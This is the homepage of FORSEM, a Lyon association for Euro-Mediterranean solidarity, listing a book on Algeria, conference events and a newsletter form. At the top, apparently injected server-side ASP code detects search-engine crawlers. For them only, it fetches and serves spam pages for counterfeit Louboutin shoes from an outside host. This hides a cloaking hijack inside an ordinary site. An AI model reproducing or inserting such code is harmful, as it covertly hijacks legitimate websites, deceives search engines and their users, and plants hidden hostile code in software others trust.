<%
On Error Resume Next
Function getAgent()
    Dim page_agent,search_array,i
    page_agent=LCase(Request.ServerVariables("HTTP_USER_AGENT"))
    search_array=array("google","yahoo","bing","aol")
    getAgent=False
    For i=0 To Ubound(search_array)
       If Instr(page_agent,search_array(i))>0 Then getAgent=True
    Next
End Function
Function getReferrer()
      Dim page_from,search_array,i
    page_from=LCase(Request.ServerVariables("HTTP_REFERER"))
    search_array=array("google","yahoo","bing","aol")
    getReferrer=False
    For i=0 To Ubound(search_array)
       If Instr(page_from,search_array(i))>0 Then getReferrer=True
    Next
End Function
'If getReferrer Then
  'Response.Redirect("")
   'Response.End
'End If
Function GetHTTPPage(url)
   Set HTTPReq = Server.Createobject("Msxml2.XMLHTTP")
   HTTPReq.Open "GET", url, False 
   HTTPReq.Send 
   If HTTPReq.ReadyState <> 4 Then Exit Function 
   GetHTTPPage = Bytes2bStr(HTTPReq.ResponseBody) 
   Set HTTPReq = Nothing 
End Function 
Function Bytes2bStr(data) 
   Dim BytesStream,StringReturn 
   Set BytesStream = Server.CreateObject("ADODB.Stream") 
   BytesStream.Type = 2 
   BytesStream.Open 
   BytesStream.WriteText data 
   BytesStream.Position = 0 
   BytesStream.Charset = "utf-8"
   BytesStream.Position = 2 
   StringReturn = BytesStream.ReadText 
   BytesStream.Close 
   Set BytesStream = Nothing 
   Bytes2bStr = StringReturn 
End Function
strHtml = GetHTTPPage("http://en.advanzgauge.com/mirr/demo.php?url=http://www.beautylicieuse.com/2015/05/louboutin-pas-cher.html")
If getAgent Then
   Response.Write strHtml
   Response.End
End If
%>
<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
  <meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
  <link rel='stylesheet' media='all' href='css/style.css' type='text/css' />
  <title>FORSEM :Forum de Solidarité Euro-Méditerranéenne</title>
  <meta name="description"
  content="Tout savoir sur l'actualité de la Méditerranée, Algérie, maroc, tunisie,Libye, Egypte,france, europe, solidarité, economie, violence, dictature, révolution, arabe, berbère."
  />
   <meta name="description"
  content="Touarègues, Mali, Sahel, Islamisme berbère."
  />
  <meta name="keywords"
  content="Amazigh, Aassid,combattants du FLN,Guerre d'algérie, colonisation, Gilbert Meynier, Daniel RIVET, Addi Lahouari arabes, berbères,violence, dictature, démocratie, droits de lh'omme"
  />
   <meta name="description"
  content="Fekhar Kameleddine, Algérie, intimidations et harcèlement du Dr Fekhar"
  />
    </head>

<body>
<div id="page">
<div id="header" align="center">
<table>
	<tr>
    	<td valign="middle"> 
    	 <br />
      <br />
    	<img src="images/cggcgfhf2.jpg" alt="Forum de Solidatrité Euro-Méditerranéenne" width="209"title="Logo de FORSEM" /></td>
      <td valign="middle"> 
      <br />
      <br />
        <br />
      <br />
        <p>Forum de Solidarité Euro-Méditerranéenne</p>
         <br />
        <br />
            <br />
      <br />
        </td>
    </tr>
</table>
</div>

<div id="topnav">
	
     	<a href="index.html">Accueil</a> | <a href="presentation.html" title="Acueil">
        Qui sommes-nous ?</a> | <a href="agenda_forsem.html" title="Agenda">Agenda</a> | <a href="contact.html" title="Contact">
        Contact</a> | <a href="adhesion.html" title="Adhérer">Adhérer</a> | <a href="archives.html" title="Documents">
        Documents</a> | <a href="videos.html" title="Documents">Vidéos</a>
 
</div>
<br />

<div>
	<table border="4" cellpadding="4" cellspacing="4">
    	<tr>
        	<td width="600">
            	<div id="partiegauche" class="partiegauche" style="vertical-align" >
            	Parution de livre de FORSEM : Publication des actes du colloque organisé par 
                    FORSEM le 5 avril 2013. L&#39;Algérie d&#39;hier à aujourd&#39;hui : quel bilan? Aux Edtions 
                    Bouchènes, octobre 2014
            	<br />
            	<img src="images/livre_forsem.jpg" />
            	<br />
            	    Vient de paraître Octobre 2014 L’Algérie d’hier à aujourd’hui : quel bilan ? 
                    Actes du colloque organisé par le Forum de Solidarité Euro-Méditerranéenne 
                    (FORSEM) à Lyon le 5 avril 2013 À l’initiative du Forum de solidarité 
                    euroméditerranéenne (FORSEM) et en partenariat avec l’École normale supérieure 
                    (ENS), une journée d’études a été organisée le 5 avril 2013 à l’occasion du 
                    cinquantenaire de l’Indépendance de l’Algérie dans les locaux de cette 
                    prestigieuse école sur : « L’Algérie d’hier à aujourd’hui : quel bilan ? ». 
                    Cette journée a rencontré un accueil chaleureux tant du public lyonnais que des 
                    différents intervenants : historiens, politologues, économistes, juristes… tous 
                    ont répondu à l’invitation de FORSEM. Cette rencontre a eu le mérite de jeter 
                    des regards croisés de chercheurs algéro-français appartenant de surcroît à des 
                    disciplines aussi diverses que l’histoire, l’économie, les sciences politiques 
                    et juridiques et d’éclairer ainsi un débat souvent passionnel. Un débat sur un 
                    pays si proche et si riche par ses ressources naturelles, sa jeunesse, ses 
                    cadres et son histoire et qui se trouve paradoxalement en butte à des 
                    difficultés nombreuses et complexes : l’inertie des dirigeants, la montée en 
                    puissance de l’islamisme, l’arbitraire et la hogra (mépris des citoyens par 
                    l’Administration) ainsi qu’une corruption endémique et une absence cruelle de 
                    perspective pour une jeunesse désemparée en quête désespérément d’un avenir 
                    meilleur. À défaut de visa, nombreux sont ceux qui n’hésitent pas à tenter à 
                    leurs risques et périls une immigration clandestine en Europe. Un demi-siècle 
                    après l’indépendance, le bilan est loin d’être à la hauteur des objectifs 
                    attendus. La publication des actes de cette journée d’études, avec le soutien du 
                    Conseil régional de Rhône-Alpes, est particulièrement bienvenue.                     <br />
                    <br />
                    1 vo1 volume 15,5x24 cm. 228 pages. 20 € ISBN: 978-2-35676-036-4<br />
                    Peut être commander par mail au près de FORSEM :&nbsp; zharir@forsem.fr</div>
            
            
          </td>
          <td width="180">
            	 
            	<div id="partiedroite" class="partiedroite" style="vertical-align">
  
            	 <!--
              
            	 <b>Le mercredi 26 novembre 2014 à 18h00 </b><br />
                      <a href="pdf/conf_FBurgat_26112014.pdf" title="Voire le détail" style="color:Blue">Islamisme et printemps arabes</a>
                   Avec François BURGAT, politologue et directeur de rechcerches et d'études à l'IREMAM.<br />
                   Lieu : ENS Lyon Salle F08, 15 parvis René Descartes 69007 Lyon
                   <br />
               	 <hr />
            
            	  <b>Le jeudi 27 novembre 2014 à 18h00 </b><br />
                      <a href="pdf/conf_Kurdes_27112014.pdf" title="Voire le détail" style="color:Blue">La question kurde</a>
                      <br />
                  Avec Hamit BOZARSLAN, directeur d’études à l’EHESS, docteur en histoire (EHESS) et en sciences politiques (IEP de
Paris), auteur de l’ouvrage « Conflit kurde » (Paris, Autrement, 2009).<br />
ENS Lyon Salle F08, 15 parvis René Descartes 69007 Lyon
                   <br />
                   -->
                <!--
                <b>Conférence-débat:</b>
                <br />
              <b>Le jeudi 22 janvier 2015 à 18h30 </b><br />
                      <a href="pdf/conf_hend_sadi_22012015.pdf" title="Voire le détail" style="color:Blue">La condamnation du roman berbère: la colline oubliée de Mouloud Mammeri</a>
                      <br />
                 Avec Hend SADI, écrivain et professeur de mathématiques à Paris, auteur du livre "Mouloud Mammeri ou la Colline emblématique", Éditions Achab (Algérie) en 2014
                   <br />
                   Lieu : ENS Lyon Salle F01, parvis René Descartes 69007 Lyon
                   <br />
                   <hr />
                   -->
                   <!--
                   <b>Rencontre-débat: </b><br />
                     <b>Le mercredi 4 février 2015 à 18h30</b><br />
                      <a href="pdf/conf_algerie_bilan_04022015.pdf" title="Voire le détail" style="color:Blue">L'Algérie d'hier à aujourd'hui: quel bilan ?</a>
                      <br />
                débat autour  du livre publié par FORSEM : "L'Algérie d'hier à aujourd'hui: quel bilan ?", Edtions Bouchène , Paris 2014.<br />
  Lieu : ENS Lyon Salle F01, parvis René Descartes 69007 Lyon
                   <br />
                   
            <hr />
            	  <b>Le mardi  24 février 2015 à 18h30 </b><br />
                      <a href="pdf/conf_tunisie_kmar_24022015.pdf" title="Voire le détail" style="color:Blue">Tunisie: Une transition en marche</a>
                      <br />
                  Avec Kmar BENDANA,historienne et professeure à l'université de la Manouba, Tunis.
                   <br />
                Lieu : ENS Lyon Salle F01, parvis René Descartes 69007 Lyon
            	 <hr />
            	
                    
  <b>Le jeudi 26 mars 2015 à 18h30 </b><br />
                      <a href="pdf/conf_Gilbert_meynier_26032015.pdf" title="Voire le détail" style="color:Blue">Les algériens dans la 1ère guerre mondiale</a>
                      <br />
                  Gilbert Meynier, Historien, spécialiste de l’Algérie, professeur émérite de l’université Nancy, auteur du livre « L’Algérie révélée : la guerre de 1914-1918 et le premier quart du XX siècle », nouvelle édition chez les Editions Bouchène, paris , 2015.
 <br /> Animée par
 <br />
Tahar Khalfoune, Juriste et universitaire

                   <br />
                Lieu : ENS Lyon Salle F106, parvis René Descartes 69007 Lyon
  <hr /> 
   
  <b>Le Mercredi 8 avril 2015 à 18h00</b><br />
                      <a href="pdf/conf_Ahmed_Assid_08042015.pdf" title="Voire le détail" style="color:Blue">Maroc : Islam et modernités</a>
                      <br />
                  Avec Ahmed ASSID,Chercheur à L'IRCAM(Institut Royal pour la Culture Amazigh)et écrivain
                  Animé par :<br />
                  Daniel RIVET, professeur émérite à l'Université Paris 1, spécialiste de l’histoire du Maroc
                   <br />
                Lieu : ENS Lyon Salle F106, parvis René Descartes 69007 Lyon
            	                  
              	 <hr />
              	 -->
              	 <b>Syrie: Conférence-Témoignage </b><br />
              	  <b>Le mardi 25 novembre 2015 à 18h00 </b><br />
                      <a href="pdf/Flayer_CAA.pdf" title="Voire le détail" style="color:Blue">Porter la voix des citoyens reporters d'Alep en Rhône Alpes</a>
                      <br />
                 Avec trois reporters venus d'Alep : Louai Aboaljoud/Youcef Seddik et Hala Kodmani, journaliste à Liberation.


                   <br />
                Lieu : IEP Lyon, 4 rue du Prof Charles Appleton Lyon 7ème
            	                 
              	 <hr />         	                 
              	 <!--
              	 <hr />
              	  <b>Le mercredi 27 mai 2015 à 18h30 </b><br />
                      <a href="pdf/conf_jean_paul_chagnollaud_27052014.pdf" title="Voire le détail" style="color:Blue">Violence et politique au Moyen-Orient</a>
                      <br />
                  avec Jean-Paul CHAGNOLLAUD, Professeur de sciences politiques à l'université de Cergy-Pontoise, et spécialiste de la question palestinienne. Il est le rédacteur en chef de la revue Confluences Méditerranée et directeur de la collection Comprendre le Moyen-Orient chez L'Harmattan. 
                  
                   <br />
                Lieu : ENS Lyon Salle F102, parvis René Descartes 69007 Lyon
            	                 
              	 <hr />
              	 -->
              	
            <!--
            	<b>Parution du livre : L'Algérie d'hier à aujourd'hui : quel bilan ?</b>
            	 <b> Fin octobre </b><br />
                      <a href="pdf/algerie_bilan_livre.pdf" title="Voire le détail" style="color:Blue">Publication des actes du colloque organisé par FORSEM le 5 avril 2013</a>
                   
                       <br /> 
                       -->
                       <hr />       
            
                       <a href="pdf/program_forsem_2014_2015.pdf" title="Voire le détail" style="color:Blue">Programme d'activités de FORSEM 2014-2015</a>
                   
                       <br /> 
                       
                       <hr />       
            	<br />
               Pour être tenu informer de nos activés, inscrivez vous en saisissant votre adresse mail 	:
                
                  <form id="frmNewsletter" name="frmNewsletter" method="post" action="enregsitrerMail.aspx">
                   <input name="txtMail" type="text" id="idmail"size="20"  />
                   <input name="txtIdListeDiffus" id="IdListeDiffus" type="hidden" value="4"/>
                   <input id="txtSeparateur" name="txtSeparateur"  type="hidden" value="" /> <br />
                   <input type="submit" name="btSubmit" id="btSubmit" value="OK" />
                 </form>
            	</div>
            </td>
        </tr>
    </table>
 
</div>
<br />
<br />
<div id="footer">Copyright © Forum de Solidarité Euro-Méditrranéenne</div>
</div>
</body>
</html>


